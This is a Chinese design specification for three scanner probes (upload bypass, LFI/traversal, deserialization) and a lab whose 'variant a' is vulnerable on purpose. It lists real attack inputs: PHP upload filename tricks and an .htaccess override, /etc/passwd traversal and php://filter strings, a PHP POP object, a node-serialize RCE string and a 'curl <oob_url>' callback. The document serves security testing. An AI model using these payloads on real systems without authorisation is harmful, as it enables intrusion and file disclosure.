# P12-B 契约：构造类检测工具（upload / LFI·traversal / 反序列化）

- 阶段：P12-B（检测深度 B：构造）
- 状态：现行（2026-12-09）
- 上游：`docs/00-PLAN.md` §3 P12；`docs/contracts/v8/P5-P6-P12A-CONTRACT.md`（同写法）
- 下游：P12-C（验证）、P12-D（链/机制库）、P5（PoC/报告）

## 1. 目的

P12-A 只解决“看得见”（GraphQL/JWT/OAuth/JS）。P12-B 解决“打得进去”：

```text
1. upload      解析绕过（双扩展名 / 大小写 / 尾点空格 / Content-Type / 多语言 polyglot / .htaccess）
2. LFI         路径遍历（../ 深度 / 双重编码 / 绝对路径 / php://filter / 空字节）
3. 反序列化     Java readObject / PHP POP / Node 原型链注入
```

每个工具都必须给出**可解释判定**（confirmed | candidate | refuted + reason + evidence），
不允许只回布尔值。

## 2. 不变量（硬）

```text
I1  判定器是纯函数（不联网、不落盘），可离线单测；网络只在 handler 里。
I2  所有出站走 app.security.egress（check_egress），超时 12s，重定向默认不跟随（upload 取回时最多 3 跳）。
I3  handler 异常一律转 {"ok": false, "error": ..., "reason": ...}，不外抛。
I4  confirmed 必须有“可复核证据”：命中的 payload id + 服务端响应片段（<=200 字）+ 判定依据。
I5  无执行证明时最高只能 candidate，不允许把“文件传上去了”说成 RCE。
I6  禁止 import app.agents.*；新代码只依赖 app.security.egress 与 httpx。
```

## 3. 工具（3 个）

### 3.1 `upload_bypass_probe`

输入：

| 字段 | 类型 | 说明 |
|---|---|---|
| url | string | 上传端点（POST，multipart/form-data） |
| field | string | 文件字段名，默认 `file` |
| filename | string | 探针基名，默认 `aias_probe` |
| marker | string | 执行证明标记，默认随机 `AIASEXEC<12hex>` |
| headers | object | 额外头（Cookie/Authorization） |
| variant | string | 靶场变体，追加 `?variant=` |
| probe_url | string | 取回地址模板，`{name}` 会被替换；默认从响应里取 `stored/path/url` |

探针集（固定 7 条，禁止随机省略）：

```text
U1 plain        aias_probe.php                       Content-Type: application/x-php
U2 dual_ext     aias_probe.php.jpg                   image/jpeg
U3 upper        aias_probe.pHp                       application/octet-stream
U4 trailing     "aias_probe.php." / "aias_probe.php "  （尾点、尾空格各一条）
U5 ctype_spoof  aias_probe.php                       image/png（内容是多语言 polyglot）
U6 polyglot     aias_probe.gif                       GIF89a 头 + php 执行标记
U7 htaccess     .htaccess                            覆盖解析（AddType application/x-httpd-php .jpg）
```

内容里带 `<?php /* [EXEC:<marker>] */ ?>`（或 `<%--[EXEC:...]--%>`），
其中 `[EXEC:<marker>]` 是**执行证明**：服务端若真的解析执行，回显里会出现该 marker。

判定（`judge_upload_probes`）：

```text
confirmed  U1..U7 任一条：取回内容里出现 marker（真执行）
candidate  有探针被接受（2xx 且拿到 stored path）且扩展名仍是可执行后缀（php/phtml/jsp/asp…）
refuted    无任何探针被接受，或全部被重命名/强制下载（reason 记录状态码与响应片段）
```

### 3.2 `lfi_traversal_probe`

输入：`url` / `param`（默认 `file`）/ `depth`（默认 6）/ `target`（默认 `/etc/passwd`）/
`signature`（默认自动：`root:x:0:0`、`[extensions]`、`flag{lfi_`）/ `headers` / `variant` / `raw`（直接给完整 URL 模板）。

payload 集：

```text
L1  ../ * depth + etc/passwd
L2  ....//....//etc/passwd（折半过滤）
L3  ..%2f..%2f..%2fetc%2fpasswd（单次编码）
L4  %252e%252e%252f%252e%252e%252fetc%252fpasswd（双重编码）
L5  /etc/passwd（绝对路径）
L6  php://filter/convert.base64-encode/resource=index.php
L7  ....\\..\\windows\\win.ini（Windows）
L8  /etc/passwd%00.png（空字节）
```

判定（`judge_traversal`）：

```text
confirmed  响应里出现 signature（root:x:0:0 / [extensions] / flag{lfi_ / base64 解出 <?php）
refuted    全部 payload 都被拒（4xx）或返回同一份正常内容（长度差 <= 5% 且无 signature）
candidate  状态/长度有差异但拿不到 signature（例如 500 但无回显）→ 需 OOB 或盲测确认
```

### 3.3 `deserialize_probe`

输入：`url` / `kind`(auto|java|php|node) / `marker` / `headers` / `variant` / `content_type` /
`oob_url`（可选，P6 回连 URL）/ `body_key`（默认 `data`）。

载荷与判定（`judge_deserialize`）：

```text
java   base64(b'\xac\xed\x00\x05' + gadget 尾巴)，Content-Type: application/x-java-serialized-object
       confirmed：响应出现 ClassNotFound/InvalidClass/StreamCorrupted/SerializationException
                  → 服务端真的把字节交给了 readObject（反序列化入口确认）
php    O:8:"LabShell":1:{s:3:"cmd";s:N:"<marker>";}
       confirmed：响应回显 marker（POP 链被触发）
node   {"rce":"_$$ND_FUNC$$_function(){return '<marker>'}()"}
       confirmed：响应回显 marker（原型链/函数反序列化被触发）
refuted  ：请求被拒（400/415/406）或响应与基线一致且无任何异常指纹
```

带 `oob_url` 时：载荷里追加强制回连（`curl <oob_url>` / `URLConnection` / `child_process`），
`confirmed` 需要 `oob_poll` 拿到 callback；工具自身只返回 `oob_required: true` 与 `oob_url`，
**不允许**在没回连的情况下报 confirmed。

## 4. 靶场（labs/L1 扩展）

在既有 `labs/L1`（18100，`variant=a|b`）新增端点，保持“同一容器两套变体”的设计：

| 端点 | variant=a（故意有漏洞） | variant=b（正确实现） |
|---|---|---|
| `POST /upload` | 不校验，原名落盘，`.php` 取回即执行 | 扩展名白名单 + magic bytes + 随机名 `.bin` + 强制下载 |
| `GET /download?file=` | 直接拼接（可 `../`、绝对路径、`php://filter`） | 规范化后必须在 `files/` 内，否则 403 |
| `POST /deserialize` | `{"data": ...}` 直接“反序列化”（php POP 触发 / java readObject 入口） | 严格 schema 白名单，其他 400 |
| `GET /flag/upload|/flag/lfi|/flag/deser` | 验收专用取 flag（对照用） | 同 |

flag 每次启动随机：`flag{upload_...}` / `flag{lfi_...}` / `flag{deser_...}`。

## 5. 验收（matrix 条目见 `docs/acceptance/matrix.json` P12B）

```text
P12B-01  L1   3 个工具注册、schema/handler 一一对应、判定器纯函数可离线单测
P12B-02  L4   upload：variant=a 拿到执行证明（confirmed + flag{upload）；variant=b refuted
P12B-03  L4   LFI：variant=a 读到 signature（flag{lfi）；variant=b refuted
P12B-04  L4   反序列化：variant=a php POP + java readObject 命中；variant=b refuted
P12B-05  L4   负向对照：健康目标（严格变体 + 随机静态站）必须 refuted，且不许报 confirmed
```

## 6. 回滚

```text
代码：git revert <commit>（新增文件删除即可，无迁移、无表变更）
靶场：docker compose -f labs/L1/docker-compose.lab-l1.yml down（不涉及数据）
```
